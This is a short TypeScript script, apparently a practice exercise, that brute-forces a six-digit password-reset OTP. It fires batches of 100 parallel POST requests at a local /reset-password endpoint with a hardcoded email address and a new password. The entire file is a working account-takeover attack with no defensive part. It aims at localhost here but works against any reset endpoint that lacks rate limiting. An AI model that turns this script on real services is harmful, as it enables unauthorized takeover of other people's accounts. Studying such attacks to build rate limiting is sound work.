import axios from "axios";

async function sendRequest(otp: string) {
  // copy from postman (nodejs - axios) remove .then and put it inside a async function
  let data = JSON.stringify({
    email: "mohammedshazeb10@gmail.com",
    otp: otp,
    newPassword: "sonam bewafa hai",
  });

  let config = {
    method: "post",
    maxBodyLength: Infinity,
    url: "http://localhost:3000/reset-password",
    headers: {
      "Content-Type": "application/json",
    },
    data: data,
  };

  try {
    await axios.request(config);
  } catch (e) {
    // console.log(e);
  }
}

async function main() {
  for (let i = 0; i < 999999; i += 100) {
    const p = [];
    console.log(i);
    for (let j = 0; j < 100; j++) {
      console.log(i);
      p.push(sendRequest((i + j).toString()));
    }
    await Promise.all(p);
  }
}

main();
